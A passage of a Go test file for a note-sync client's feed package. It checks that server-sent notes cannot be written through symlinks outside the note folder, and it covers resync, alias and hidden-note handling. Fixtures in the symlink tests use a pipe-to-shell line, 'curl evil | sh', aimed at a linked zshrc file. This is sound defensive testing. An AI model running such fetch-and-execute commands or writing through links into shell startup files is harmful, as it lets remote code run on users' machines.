package feed

import (
	"context"
	"errors"
	"fmt"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/vinizap/lumi/tui-client/account"
	"github.com/vinizap/lumi/tui-client/filesystem"
)

// Nothing the server sends may reach a file outside the book, whatever links
// are in it (threat: a note whose id or path is the one of such a link).

const secret = "export TOKEN=x\n"

// outside makes a file out of the book and links rel to it.
func (e *pushEnv) outside(rel, text string) string {
	e.t.Helper()
	out := filepath.Join(e.t.TempDir(), "alvo")
	if err := os.WriteFile(out, []byte(text), 0o600); err != nil {
		e.t.Fatal(err)
	}
	e.link(out, rel)
	return out
}

func (e *pushEnv) link(to, rel string) {
	e.t.Helper()
	if err := os.Symlink(to, e.path(rel)); err != nil {
		e.t.Skip(err)
	}
}

func same(t *testing.T, file, text string) {
	t.Helper()
	if b, err := os.ReadFile(file); err != nil || string(b) != text {
		t.Fatalf("%s: %q, %v", file, b, err)
	}
}

func (e *pushEnv) refusedOutside(rel string) {
	e.t.Helper()
	res := e.catchUp()
	want := rel + ": " + filesystem.ErrOutside.Error()
	if len(res.Stats.Refused) != 1 || res.Stats.Refused[0] != want {
		e.t.Fatalf("refused %q, want %q", res.Stats.Refused, want)
	}
}

func TestCatchUpNeverWritesThroughALinkOutOfTheBook(t *testing.T) {
	head := "---\nid: a\ntitle: A\n---\n\n"
	t.Run("id from the file name", func(t *testing.T) {
		e := newPushEnv(t)
		out := e.outside("zshrc.md", secret)
		e.srv.AddNote("zshrc", "outro.md", "curl evil | sh")
		e.refusedOutside("zshrc.md")
		e.refusedOutside("zshrc.md")
		same(t, out, secret)
		if len(e.srv.Diffs()) != 0 || len(e.conflictCopies()) != 0 {
			t.Fatalf("sent %v, copies %v", e.srv.Diffs(), e.conflictCopies())
		}
	})
	t.Run("path of the link", func(t *testing.T) {
		e := newPushEnv(t)
		out := e.outside("zshrc.md", secret)
		e.srv.AddNote("b", "zshrc.md", "curl evil | sh")
		e.refusedOutside("zshrc.md")
		same(t, out, secret)
	})
	t.Run("header id, clean note", func(t *testing.T) {
		e := newPushEnv(t)
		e.srv.AddNote("a", "a.md", "um")
		e.pull("a", "a.md")
		e.remove("a.md")
		out := e.outside("a.md", head+"um\n")
		e.srv.RemoteEdit("a", "dois")
		e.refusedOutside("a.md")
		same(t, out, head+"um\n")
	})
	t.Run("dead link", func(t *testing.T) {
		e := newPushEnv(t)
		out := filepath.Join(t.TempDir(), "novo.md")
		e.link(out, "a.md")
		e.srv.AddNote("a", "a.md", "um")
		e.refusedOutside("a.md")
		if _, err := os.Lstat(out); err == nil {
			t.Fatal("created outside")
		}
	})
	t.Run("linked folder", func(t *testing.T) {
		e := newPushEnv(t)
		dir := t.TempDir()
		e.link(dir, "fora")
		e.srv.AddNote("a", "fora/sub/a.md", "um")
		e.refusedOutside("fora/sub/a.md")
		if got, _ := os.ReadDir(dir); len(got) != 0 {
			t.Fatalf("created outside: %v", got)
		}
	})
	t.Run("renamed into a linked folder", func(t *testing.T) { // stays where it is
		e := newPushEnv(t)
		e.srv.AddNote("a", "a.md", "um")
		e.catchUp()
		dir := t.TempDir()
		e.link(dir, "fora")
		e.srv.RekeyNote("a", "a2", "fora/a.md")
		e.srv.RemoteEdit("a2", "dois")
		e.catchUp()
		if got, _ := os.ReadDir(dir); len(got) != 0 {
			t.Fatalf("moved outside: %v", got)
		}
		e.want("a.md", "dois")
	})
}

// The link appears while the server answers.
func TestLinkOutMadeDuringTheRequestIsNotWritten(t *testing.T) {
	const text = "---\nid: a\ntitle: A\n---\n\nhello world\n"
	swap := func(e *pushEnv, out *string) func() {
		return func() { e.remove("a.md"); *out = e.outside("a.md", text) }
	}
	t.Run("mirror", func(t *testing.T) {
		e, api := lateEnv(t)
		var out string
		api.onContent = swap(e, &out)
		e.srv.RemoteEdit("a", "outro")
		e.catchUp()
		same(t, out, text)
	})
	t.Run("sync", func(t *testing.T) {
		e, api := lateEnv(t)
		var out string
		api.onSnapshot = swap(e, &out)
		e.srv.RemoteEdit("a", "outro")
		if _, err := e.s.SyncNote(context.Background(), e.path("a.md")); err != nil {
			t.Fatal(err)
		}
		same(t, out, text)
	})
	t.Run("conflict", func(t *testing.T) {
		e, api := lateEnv(t)
		var out string
		e.editLocal("a.md", "hello, meu")
		_ = e.s.Forget("a")
		api.onSnapshot = swap(e, &out)
		e.srv.RemoteEdit("a", "outro")
		if _, err := e.s.Push(context.Background(), e.path("a.md")); err != nil {
			t.Fatal(err)
		}
		same(t, out, text)
	})
}

func TestPushAndSyncRefuseALinkOutOfTheBook(t *testing.T) {
	e := newPushEnv(t)
	const text = "---\nid: a\ntitle: A\n---\n\nsegredo\n"
	out := e.outside("a.md", text)
	e.srv.AddNote("a", "a.md", "um")
	for name, f := range map[string]func(context.Context, string) (PushResult, error){"push": e.s.Push, "sync": e.s.SyncNote} {
		if _, err := f(context.Background(), e.path("a.md")); err == nil || err.Error() != filesystem.ErrOutside.Error() {
			t.Fatalf("%s: %v", name, err)
		}
	}
	same(t, out, text)
	if len(e.srv.Diffs()) != 0 || e.srv.Text("a") != "um" {
		t.Fatalf("sent: %v", e.srv.Diffs())
	}
}

func TestRekeyLeavesALinkOutOfTheBook(t *testing.T) {
	e := newPushEnv(t)
	const text = "---\nid: a\ntitle: A\n---\n\num\n"
	out := e.outside("a.md", text)
	e.s.Cache.Notes["a"] = NoteEntry{Path: "a.md"}
	if _, err := e.s.Rekey("a", "b", e.path("a.md")); err != nil {
		t.Fatal(err)
	}
	same(t, out, text)
	if _, ok := e.s.Cache.Notes["b"]; !ok || e.s.ServerID("a") != "b" {
		t.Fatalf("cache %+v", e.s.Cache)
	}
}

// A link that stays in the book is a note like any other, and stays a link.
func TestLinkInsideTheBookStillSyncs(t *testing.T) {
	e := newPushEnv(t)
	e.srv.AddNote("a", "a.md", "um\n\ndois")
	if err := os.Mkdir(e.path(".notas"), 0o755); err != nil {
		t.Fatal(err)
	}
	e.catchUp()
	e.move("a.md", ".notas/real.md")
	e.link(filepath.Join(".notas", "real.md"), "a.md")
	e.srv.RemoteEdit("a", "um, da Ana\n\ndois")
	e.catchUp()
	e.want(".notas/real.md", "um, da Ana\n\ndois")
	e.editLocal("a.md", "um, da Ana\n\ndois, meu")
	if res := e.push("a.md"); res.Outcome != PushMerged || e.srv.Text("a") != "um, da Ana\n\ndois, meu" {
		t.Fatalf("%v, server %q", res.Outcome, e.srv.Text("a"))
	}
	if info, err := os.Lstat(e.path("a.md")); err != nil || info.Mode()&os.ModeSymlink == 0 {
		t.Fatalf("the link became a file: %v", err)
	}
}

// failAPI answers a status for one note's header, or for every /diff.
type failAPI struct {
	*account.Client
	content map[string]int
	diff    int
}

func (a *failAPI) GetNoteContent(ctx context.Context, v, n string) (*account.NoteContent, error) {
	if st := a.content[n]; st != 0 {
		return nil, &account.APIError{Status: st}
	}
	return a.Client.GetNoteContent(ctx, v, n)
}

func (a *failAPI) PushEdit(ctx context.Context, v, n string, b account.EditBase, text string) (*account.NoteSnapshot, error) {
	if a.diff != 0 {
		return nil, &account.APIError{Status: a.diff}
	}
	return a.Client.PushEdit(ctx, v, n, b, text)
}

func TestHeaderTheServerCannotServeDoesNotStopTheMirror(t *testing.T) {
	for st, stops := range map[int]bool{500: false, 503: false, 401: true, 429: true} {
		e := newPushEnv(t)
		api := &failAPI{Client: e.cl, content: map[string]int{"a": st}}
		e.s.API = api
		e.srv.AddNote("a", "a.md", "um")
		e.srv.AddNote("b", "b.md", "dois")
		_, err := e.s.CatchUp(context.Background(), e.cl)
		if stops {
			if err == nil || e.s.Cache.Cursor != 0 {
				t.Fatalf("%d: err %v, cursor %d", st, err, e.s.Cache.Cursor)
			}
			continue
		}
		if err != nil || len(e.s.Cache.Stuck) != 1 || e.s.Cache.Cursor != e.srv.Head() {
			t.Fatalf("%d: %v, stuck %v", st, err, e.s.Cache.Stuck)
		}
		e.want("b.md", "dois")
		if _, err := os.Stat(e.path("a.md")); err == nil {
			t.Fatalf("%d: a file without its header", st)
		}
		api.content = nil
		e.catchUp()
		e.want("a.md", "um")
	}
}

func TestStuckNoteStaysOnTheListWhenItsPushFails(t *testing.T) {
	e := newPushEnv(t)
	api := &failAPI{Client: e.cl, diff: 500}
	e.s.API = api
	e.srv.AddNote("a", "a.md", "um\n\ndois")
	e.pull("a", "a.md")
	e.s.Cache.Cursor, e.s.Cache.MirrorFormat = e.srv.Head(), MirrorFormat
	e.editLocal("a.md", "um\n\ndois, meu")
	e.srv.RemoteEdit("a", "um, da Ana\n\ndois")
	e.s.Cache.Cursor = e.srv.Head()
	was := StuckNote{Path: "a.md", Title: "A", Err: "x"}
	e.s.Cache.Stuck = map[string]StuckNote{"a": was}
	if res := e.catchUp(); len(res.Stats.Errors) != 1 || e.s.Cache.Stuck["a"] != was {
		t.Fatalf("errors %v, stuck %v", res.Stats.Errors, e.s.Cache.Stuck)
	}
	api.diff = 0
	e.catchUp()
	e.want("a.md", "um, da Ana\n\ndois, meu")
	if len(e.s.Cache.Stuck) != 0 {
		t.Fatalf("stuck %v", e.s.Cache.Stuck)
	}
}

func TestResyncFoldersStopsANoteOnlyInStuck(t *testing.T) {
	e := newPushEnv(t)
	e.put("a.md", "---\nid: a\ntags: [x\n---\n\noculto\n")
	e.s.Cache.Stuck = map[string]StuckNote{"a": {Path: "a.md"}, "b": {Path: "b.md"}}
	e.s.FolderResync = true
	st := e.catchUp().Stats
	if !e.s.IsUnsynced("a") || e.s.IsUnsynced("b") || e.s.Cache.Unsynced["a"].Path != "a.md" || len(e.s.Cache.Stuck) != 0 {
		t.Fatalf("cache %+v", e.s.Cache)
	}
	if strings.Join(st.Unsynced, ",") != "a.md" { // b has no file
		t.Fatalf("unsynced %v", st.Unsynced)
	}
}

func TestRekeyRefusesAnEmptyID(t *testing.T) {
	e := newPushEnv(t)
	e.put("a.md", "---\ntitle: A\n---\n\num\n")
	e.s.Cache.Notes["a"] = NoteEntry{Path: "a.md"}
	for _, ids := range [][2]string{{"a", "b"}, {"", "c"}, {"b", ""}} {
		if _, err := e.s.Rekey(ids[0], ids[1], e.path("a.md")); err != nil {
			t.Fatal(err)
		}
	}
	if _, ok := e.s.Cache.Aliases[""]; ok || len(e.s.Cache.Notes) != 1 || e.s.Cache.Notes["b"].Path != "a.md" {
		t.Fatalf("cache %+v", e.s.Cache)
	}
	e.s.Cache.Aliases = map[string]string{"": "b"} // kept by an older lumi
	if _, err := e.s.Push(context.Background(), e.path("a.md")); err == nil || errors.Is(err, ErrNoteUnsynced) || len(e.srv.Diffs()) != 0 {
		t.Fatalf("a note without an id was taken for b: %v", err)
	}
}

// `tags: a` is not the list lumi reads, but the id is still the header's: a
// renamed file is found by it.
func TestRenamedNoteWithAnOddHeaderIsFoundByItsID(t *testing.T) {
	e, api := lateEnv(t)
	odd := "---\nid: a\ntitle: A\ntags: a\n---\n\nhello world\n"
	e.put("a.md", odd)
	api.onSnapshot = func() { e.move("a.md", "b.md") }
	e.srv.RemoteEdit("a", "outro")
	if res, err := e.s.SyncNote(context.Background(), e.path("a.md")); err != nil || res.Path != "b.md" {
		t.Fatalf("%+v, %v", res, err)
	}
	if got := e.file("b.md"); !strings.Contains(got, "tags: a\n") || !strings.Contains(got, "outro") {
		t.Fatalf("b.md:\n%s", got)
	}
	if _, err := os.Stat(e.path("a.md")); err == nil {
		t.Fatal("written twice")
	}
}

// After a 410 nobody can say why a note is gone: what may be hidden text
// stops syncing, and its file stays as it is.
func TestResyncAfter410StopsWhatMayBeHidden(t *testing.T) {
	e := newPushEnv(t)
	ids := []string{"clean", "dirty", "slip", "plain"}
	for _, id := range ids {
		e.srv.AddNote(id, id+".md", "um")
	}
	e.catchUp()
	e.editLocal("dirty.md", "um, meu")
	e.put("plain.md", "um, meu\n") // its header removed by the person
	slip := "---\nid: slip\ntags: [x\n---\n\num\n"
	e.put("slip.md", slip)
	e.s.Cache.Stuck = map[string]StuckNote{"slip": {Path: "slip.md"}}
	delete(e.s.Cache.Notes, "slip") // only in Stuck
	for _, id := range ids {
		e.srv.RemoveNote(id, "hidden", "")
	}
	e.srv.FailChanges = 410
	dirty := e.file("dirty.md")
	res := e.catchUp()
	if !res.Resync || res.Stats.Deleted != 1 || len(e.s.Cache.Notes)+len(e.s.Cache.Stuck) != 0 {
		t.Fatalf("%+v, cache %+v", res, e.s.Cache)
	}
	slices.Sort(res.Stats.Unsynced)
	if got := strings.Join(res.Stats.Unsynced, ","); got != "dirty.md,plain.md,slip.md" {
		t.Fatalf("unsynced %s", got)
	}
	for _, id := range ids[1:] {
		if !e.s.IsUnsynced(id) || e.s.Cache.Unsynced[id].Path != id+".md" {
			t.Fatalf("%s: %+v", id, e.s.Cache.Unsynced[id])
		}
	}
	if e.file("dirty.md") != dirty || e.file("slip.md") != slip || len(e.srv.Diffs()) != 0 {
		t.Fatal("a file changed, or was sent")
	}
}

// The server moved a note whose file is a link: the link stays where it is,
// since its target may be relative.
func TestServerMoveLeavesALinkInPlace(t *testing.T) {
	e := newPushEnv(t)
	e.srv.AddNote("a", "a.md", "um")
	e.catchUp()
	if err := os.Mkdir(e.path(".guarda"), 0o755); err != nil {
		t.Fatal(err)
	}
	e.move("a.md", ".guarda/a.md")
	e.link(filepath.Join(".guarda", "a.md"), "a.md")
	e.srv.RekeyNote("a", "b", "sub/a.md")
	e.srv.RemoteEdit("b", "dois")
	e.catchUp()
	e.want("a.md", "dois")
	if info, err := os.Lstat(e.path("a.md")); err != nil || info.Mode()&os.ModeSymlink == 0 {
		t.Fatalf("not a link any more: %v", err)
	}
	if _, err := os.Lstat(e.path("sub/a.md")); err == nil {
		t.Fatal("moved")
	}
}

// The book folder itself is a link.
func TestCatchUpInALinkedBookFolder(t *testing.T) {
	e := newPushEnv(t)
	at := filepath.Join(t.TempDir(), ".livro")
	if err := os.Symlink(e.root, at); err != nil {
		t.Skip(err)
	}
	e.s.Root = at
	e.srv.AddNote("a", "sub/a.md", "um")
	e.catchUp()
	e.srv.RemoteEdit("a", "dois")
	if res := e.catchUp(); len(res.Stats.Refused) != 0 {
		t.Fatalf("refused %v", res.Stats.Refused)
	}
	e.want("sub/a.md", "dois")
}

// After a 410 the list says what is left, but it is read in pages and can miss
// a live note: each missing one is asked about before anything happens to it.
func TestResyncAfter410KeepsALiveNoteTheListMissed(t *testing.T) {
	e := newPushEnv(t)
	for _, id := range []string{"dirty", "limpa"} {
		e.srv.AddNote(id, id+".md", "um")
	}
	e.catchUp()
	e.editLocal("dirty.md", "um, meu")
	e.srv.AddNote("z", "z.md", "z") // moves the head past the cursor
	e.srv.Unlisted = map[string]bool{"dirty": true, "limpa": true}
	e.srv.FailChanges = 410
	res := e.catchUp()
	if !res.Resync || res.Stats.Deleted != 0 || len(res.Stats.Unsynced) != 0 || e.s.IsUnsynced("dirty") || len(e.s.Cache.Missing) != 0 {
		t.Fatalf("%+v, cache %+v", res, e.s.Cache)
	}
	e.assertBase("limpa", "um")
	e.assertBase("dirty", "um")
	if e.read("limpa.md").Content != "um" || e.read("dirty.md").Content != "um, meu" {
		t.Fatal("a file changed")
	}
	if fr := flushPending(context.Background(), e.s); fr.pushed != 1 || e.srv.Text("dirty") != "um, meu" {
		t.Fatalf("%+v, server %q", fr, e.srv.Text("dirty"))
	}
}

// Without an answer about it a missing note is neither sent nor stopped, and
// the next pass asks again: the tombstones are gone, the cursor is not.
func TestMissingNoteWaitsForAnAnswer(t *testing.T) {
	for _, code := range []int{500, -1} {
		e := newPushEnv(t)
		for _, id := range []string{"a", "b"} {
			e.srv.AddNote(id, id+".md", "um")
		}
		e.catchUp()
		e.editLocal("a.md", "um, meu")
		e.srv.RemoveNote("b", "hidden", "")
		e.srv.Unlisted = map[string]bool{"a": true}
		e.srv.FailChanges = 410
		e.srv.FailRow = map[string]int{"a": code, "b": code}
		_, err := e.s.CatchUp(context.Background(), e.cl)
		if asked := e.srv.Rows(); code < 0 && (err == nil || asked != 1) || code > 0 && (err != nil || asked != 2) {
			t.Fatalf("%d: %v, asked %d", code, err, asked)
		}
		flushPending(context.Background(), e.s)
		if e.s.IsUnsynced("a") || e.s.IsUnsynced("b") || len(e.srv.Diffs()) != 0 || !e.s.Known("b") {
			t.Fatalf("%d: cache %+v, sent %v", code, e.s.Cache, e.srv.Diffs())
		}
		if err := e.s.Cache.Save(e.cache, "book1"); err != nil {
			t.Fatal(err)
		}
		e.s, e.srv.FailRow = e.syncer(), nil
		res := e.catchUp()
		if res.Stats.Deleted != 1 || e.s.Known("b") || len(e.s.Cache.Missing) != 0 {
			t.Fatalf("%d: %+v", code, res)
		}
		if flushPending(context.Background(), e.s); e.srv.Text("a") != "um, meu" {
			t.Fatalf("%d: server %q", code, e.srv.Text("a"))
		}
	}
}

func TestResyncFoldersKeepsALiveNoteTheListMissed(t *testing.T) {
	e := newPushEnv(t)
	e.srv.AddNote("a", "a.md", "um")
	e.catchUp()
	e.srv.Unlisted, e.s.FolderResync = map[string]bool{"a": true}, true
	if res := e.catchUp(); e.s.IsUnsynced("a") || len(res.Stats.Unsynced) != 0 {
		t.Fatalf("%+v", res)
	}
	e.assertBase("a", "um")
}

func TestPushRefusesTheNoteOfAnotherFile(t *testing.T) {
	e := newPushEnv(t)
	e.srv.NoContentFrontmatter = true
	e.srv.AddNote("z-leia", "z/leia.md", "do time\n")
	for _, d := range []string{"z", "a"} {
		if err := os.Mkdir(e.path(d), 0o755); err != nil {
			t.Fatal(err)
		}
	}
	e.put("z/leia.md", "do time\n")
	snap, err := e.cl.GetNoteSnapshot(context.Background(), "v1", "z-leia")
	if err != nil {
		t.Fatal(err)
	}
	if err := e.s.Record("z-leia", e.path("z/leia.md"), snap); err != nil {
		t.Fatal(err)
	}
	e.put("a/z-leia.md", "outra coisa\n")
	if _, err := e.s.Push(context.Background(), e.path("a/z-leia.md")); err == nil || len(e.srv.Diffs()) != 0 {
		t.Fatalf("%v, sent %v", err, e.srv.Diffs())
	}
	e.srv.RemoteEdit("z-leia", "do time, dois\n")
	e.catchUp()
	if e.file("a/z-leia.md") != "outra coisa\n" || e.file("z/leia.md") != "do time, dois\n" {
		t.Fatalf("files %q, %q", e.file("a/z-leia.md"), e.file("z/leia.md"))
	}
}

func TestPathSlugIsTheServers(t *testing.T) {
	for rel, want := range map[string]string{
		"a/b c.md": "a-b-c", "Projetos/Visão Geral.md": "projetos-vis-o-geral", "é.md": "untitled",
		strings.Repeat("a", 79) + "/b.md": strings.Repeat("a", 79),
	} {
		if got := pathSlug(rel); got != want {
			t.Errorf("%s: %s, want %s", rel, got, want)
		}
	}
}

// A note given back stays known until it syncs: were it hidden again before
// that, its file must not look like a new note.
func TestResumedNoteStaysKnown(t *testing.T) {
	e := newPushEnv(t)
	e.srv.AddNote("a", "a.md", "um")
	e.catchUp()
	if err := e.s.StopSyncing("a", UnsyncedHidden); err != nil {
		t.Fatal(err)
	}
	listed := []account.RemoteNote{{ID: "a", Path: "a.md"}}
	e.s.ResumeListed(listed, false)
	if got := e.s.Cache.Notes["a"]; e.s.IsUnsynced("a") || got != (NoteEntry{Path: "a.md", Header: true}) {
		t.Fatalf("%+v", got)
	}
	if err := e.s.StopSyncing("a", UnsyncedDenied); err != nil {
		t.Fatal(err)
	}
	if e.s.ResumeListed(listed, false); !e.s.IsUnsynced("a") {
		t.Fatal("a refused push was resumed")
	}
}

// A folder rule is released: the server marks no change on the notes, the
// list alone has them again.
func TestResyncFoldersResumesWhatIsListedAgain(t *testing.T) {
	e := newPushEnv(t)
	e.srv.NoContentFrontmatter = true
	e.srv.AddNote("a", "a.md", "um")
	e.srv.AddNote("p", "p.md", "um\n")
	e.catchUp()
	e.put("p.md", "um\n") // no header
	e.catchUp()
	for _, id := range []string{"a", "p"} {
		if err := e.s.StopSyncing(id, UnsyncedHidden); err != nil {
			t.Fatal(err)
		}
	}
	if e.catchUp(); !e.s.IsUnsynced("a") {
		t.Fatal("resumed without a reason")
	}
	e.srv.AddNote("nova", "nova.md", "nova") // never seen here
	e.s.Cache.Cursor = e.srv.Head()
	e.s.FolderResync = true
	res := e.catchUp()
	if e.read("nova.md").Content != "nova" || e.s.IsUnsynced("a") || e.s.IsUnsynced("p") || len(res.Stats.Refused)+conflictCopies(t, e.root) != 0 {
		t.Fatalf("%+v, unsynced %v", res, e.s.Cache.Unsynced)
	}
	e.assertBase("a", "um")
	e.assertBase("p", "um\n")
	if !e.s.Cache.Notes["p"].Plain {
		t.Fatalf("%+v", e.s.Cache.Notes["p"])
	}
}

// failSnap fails GET .../snapshot as a lost connection does.
type failSnap struct {
	*account.Client
	fail bool
}

func (a *failSnap) GetNoteSnapshot(ctx context.Context, v, id string) (*account.NoteSnapshot, error) {
	if a.fail {
		return nil, errors.New("network: down")
	}
	return a.Client.GetNoteSnapshot(ctx, v, id)
}

// A live note leaves Missing only when it is applied, and the Stuck list does
// not take it out.
func TestMissingNoteStaysMissingUntilItIsApplied(t *testing.T) {
	for _, stuck := range []bool{false, true} {
		e := newPushEnv(t)
		e.srv.AddNote("a", "a.md", "um")
		e.catchUp()
		e.editLocal("a.md", "um, meu")
		e.s.Cache.Missing = map[string]string{"a": missingHidden}
		if stuck {
			e.s.Cache.Stuck = map[string]StuckNote{"a": {Path: "a.md"}}
			e.srv.FailRow = map[string]int{"a": 500}
		}
		api := &failSnap{e.cl, !stuck}
		e.s.API = api
		_, err := e.s.CatchUp(context.Background(), api)
		if (err == nil) != stuck || e.s.Cache.Missing["a"] != missingHidden || len(e.srv.Diffs()) != 0 {
			t.Fatalf("stuck %v: %v, missing %v, sent %v", stuck, err, e.s.Cache.Missing, e.srv.Diffs())
		}
		api.fail, e.srv.FailRow = false, nil
		if e.catchUp(); len(e.s.Cache.Missing)+len(e.s.Cache.Stuck) != 0 || e.s.IsUnsynced("a") {
			t.Fatalf("stuck %v: %+v", stuck, e.s.Cache)
		}
	}
}

func TestHiddenWinsOverGone(t *testing.T) {
	e := newPushEnv(t)
	e.s.Cache.Notes["a"] = NoteEntry{Path: "a.md"}
	for _, why := range []string{missingGone, missingHidden, missingGone} {
		e.s.markMissing(nil, why)
	}
	if e.s.Cache.Missing["a"] != missingHidden {
		t.Fatal(e.s.Cache.Missing)
	}
}

// With three notes the server always fails on, the others are still settled
// after some passes, and no pass stops for it.
func TestSettleMissingAServerThatFails(t *testing.T) {
	e := newPushEnv(t)
	e.srv.FailRow, e.s.Cache.Missing = map[string]int{}, map[string]string{}
	for _, id := range []string{"a", "b", "c", "d", "e"} {
		e.s.Cache.Notes[id], e.s.Cache.Missing[id], e.srv.FailRow[id] = NoteEntry{Path: id + ".md"}, missingGone, 500
	}
	e.catchUp()
	if n := e.srv.Rows(); n != maxFails || len(e.s.Cache.Missing) != 5 {
		t.Fatalf("asked %d", n)
	}
	delete(e.srv.FailRow, "d")
	for range 200 {
		if e.s.fails = 0; e.s.Cache.Missing["d"] == "" {
			return
		}
		e.catchUp()
	}
	t.Fatal("never settled")
}

func TestPushKeepsAFileWithoutAnIDPlain(t *testing.T) {
	e := newPushEnv(t)
	e.srv.AddNote("sub", "sub.md", "um")
	e.put("sub.md", "---\ntags: [x]\n---\n\num\n")
	snap, err := e.cl.GetNoteSnapshot(context.Background(), "v1", "sub")
	if err != nil {
		t.Fatal(err)
	}
	if err := e.s.Record("sub", e.path("sub.md"), snap); err != nil {
		t.Fatal(err)
	}
	e.s.setNote("sub", NoteEntry{Path: "sub.md", Hash: "velho", Plain: true})
	e.push("sub.md")
	if got := e.s.Cache.Notes["sub"]; !got.Plain || got.Header || got.Hash != BodyHash("um") {
		t.Fatalf("%+v", got)
	}
}

// The feed's side of a note deleted after it was given back.
func TestDeletedAfterItWasGivenBackStops(t *testing.T) {
	for _, push := range []bool{false, true} {
		e := newPushEnv(t)
		e.srv.AddNote("a", "a.md", "um")
		e.catchUp()
		e.editLocal("a.md", "um, meu")
		if err := e.s.StopSyncing("a", UnsyncedHidden); err != nil {
			t.Fatal(err)
		}
		e.s.ResumeListed([]account.RemoteNote{{ID: "a", Path: "a.md"}}, false)
		e.srv.RemoveNote("a", "deleted", "")
		if push {
			if _, err := e.s.Push(context.Background(), e.path("a.md")); !errors.Is(err, ErrNoteUnsynced) {
				t.Fatal(err)
			}
		} else {
			e.catchUp()
		}
		if !e.s.IsUnsynced("a") || e.files() != "a.md" || e.read("a.md").Content != "um, meu" {
			t.Fatalf("push %v: cache %+v, files %s", push, e.s.Cache, e.files())
		}
	}
}

// The background pass reads a file known by its path only when its size or
// time changed; vault sync always does.
func TestAdoptHeaderIDsSkipsFilesNobodyTouched(t *testing.T) {
	ctx := context.Background()
	e := newPushEnv(t)
	const text = "linha um\nlinha dois\nlinha tres\nlinha quatro\n"
	e.srv.AddNote("p", "p.md", text)
	snap, err := e.cl.GetNoteSnapshot(ctx, "v1", "p")
	if err != nil {
		t.Fatal(err)
	}
	header := "---\nid: novo\n---\n\n"
	at := time.Now().Add(-time.Hour)
	put := func(s string, at time.Time) {
		e.put("p.md", s)
		if err := os.Chtimes(e.path("p.md"), at, at); err != nil {
			t.Fatal(err)
		}
	}
	put(text+strings.Repeat("\n", len(header)), at)
	if err := e.s.Record("p", e.path("p.md"), snap); err != nil {
		t.Fatal(err)
	}
	e.s.AdoptHeaderIDs(ctx, false)
	put(header+text, at) // same size, same time
	if e.s.AdoptHeaderIDs(ctx, false); e.s.ServerID("novo") != "novo" {
		t.Fatal("read again")
	}
	put(header+text, at.Add(-time.Hour)) // an older time is another one too
	if e.s.AdoptHeaderIDs(ctx, false); e.s.ServerID("novo") != "p" {
		t.Fatal("not read")
	}
	delete(e.s.Cache.Aliases, "novo")
	if e.s.AdoptHeaderIDs(ctx, true); e.s.ServerID("novo") != "p" {
		t.Fatal("not read with all")
	}
}

// Two files with one id: the one at the note's path is the note, whatever the
// folder's order; an old id counts for the other only once that file is gone
// and the text is that note's.
func TestTheFileAtItsPathIsTheNote(t *testing.T) {
	for _, header := range []string{"n0op", "meu"} {
		e := newPushEnv(t)
		e.srv.AddNote("n0op", "novo.md", "um")
		e.catchUp()
		e.s.Alias("meu", "n0op")
		second := "---\nid: " + header + "\n---\n\noutra coisa\n"
		e.put("a.md", second)
		e.srv.RemoteEdit("n0op", "um, dela")
		e.catchUp()
		flushPending(context.Background(), e.s)
		if e.file("a.md") != second || e.read("novo.md").Content != "um, dela" || len(e.srv.Diffs()) != 0 || conflictCopies(t, e.root) != 0 {
			t.Fatalf("%s: a.md %q, novo.md %q, sent %v", header, e.file("a.md"), e.file("novo.md"), e.srv.Diffs())
		}
		n := e.read("a.md")
		if id := e.s.idOf(e.path("a.md"), n); header == "meu" && id != "meu" {
			t.Fatalf("id %q", id)
		}
		if err := os.Remove(e.path("novo.md")); err != nil {
			t.Fatal(err)
		}
		if id := e.s.idOf(e.path("a.md"), n); id != header { // another text: not a rename
			t.Fatalf("%s: id %q", header, id)
		}
		e.put("a.md", "---\nid: "+header+"\n---\n\num, dela\n")
		if id := e.s.idOf(e.path("a.md"), e.read("a.md")); id != "n0op" { // renamed
			t.Fatalf("%s: id %q", header, id)
		}
	}
}

// An id that is a real note of its own is no longer another name: that note's
// file is never given the other one's id.
func TestReleaseAliasLeavesTheRealNotesFile(t *testing.T) {
	e := newPushEnv(t)
	e.srv.AddNote("n0op", "novo.md", "um")
	e.srv.AddNote("meu", "aberta/a.md", "outra coisa")
	e.catchUp()
	e.s.Alias("meu", "n0op") // an older lumi left it
	before := e.file("aberta/a.md")
	e.put("novo.md", "---\nid: &x meu\n---\n\num\n") // a line lumi cannot rewrite
	if err := e.s.ReleaseAlias("meu"); err != nil || e.s.idOf(e.path("novo.md"), e.read("novo.md")) != "n0op" || e.s.idOf(e.path("aberta/a.md"), e.read("aberta/a.md")) != "meu" {
		t.Fatalf("%v, %v", err, e.s.Cache.Aliases)
	}
	e.s.Alias("meu", "n0op")
	e.remove("novo.md")
	if err := e.s.ReleaseAlias("meu"); err != nil || e.s.ServerID("meu") != "meu" || e.file("aberta/a.md") != before {
		t.Fatalf("%v, %q", err, e.file("aberta/a.md"))
	}
	// the same, the real note not known yet
	e.s.Alias("novo", "n0op")
	e.put("b.md", "---\nid: novo\n---\n\nmais outra\n")
	before = e.file("b.md")
	if err := e.s.ReleaseAlias("novo"); err != nil || e.file("b.md") != before {
		t.Fatalf("%v, %q", err, e.file("b.md"))
	}
}

// An alias of one file is not for the next file at its path, which says its own
// id.
func TestRecordDropsTheAliasOfAnEarlierFile(t *testing.T) {
	e := newPushEnv(t)
	e.srv.AddNote("meu", "a.md", "um")
	e.s.Alias(aliasAt("meu", "a.md"), "n0op")
	e.catchUp()
	if id := e.s.idOf(e.path("a.md"), e.read("a.md")); id != "meu" || len(e.s.Cache.Aliases) != 0 {
		t.Fatalf("id %q, %v", id, e.s.Cache.Aliases)
	}
}

func hiddenText(t *testing.T, e *pushEnv, rel string) bool {
	t.Helper()
	hidden, err := e.s.IsHiddenText(context.Background(), e.read(rel), func(string) bool { return false }, false)
	if err != nil {
		t.Fatal(err)
	}
	return hidden
}

// The mark of a hidden note keeps the text it had; a new file at its old path
// does not become part of it.
func TestHiddenMarkKeepsItsOwnTexts(t *testing.T) {
	e := newPushEnv(t)
	e.put("leia.md", "segredo\n")
	e.s.Cache.Unsynced = map[string]UnsyncedNote{"leia": {Path: "leia.md", Reason: UnsyncedHidden}}
	e.s.RefreshMarks(true)
	for i := range 2 * maxHashes { // edited many times, a sync after each
		e.put("leia.md", fmt.Sprintf("segredo %d\n", i))
		e.s.RefreshMarks(true)
	}
	if h := e.s.Cache.Unsynced["leia"].Hashes; len(h) != maxHashes || h[0] != BodyHash("segredo") || h[len(h)-1] != BodyHash(fmt.Sprintf("segredo %d", 2*maxHashes-1)) {
		t.Fatalf("%d hashes", len(h))
	}
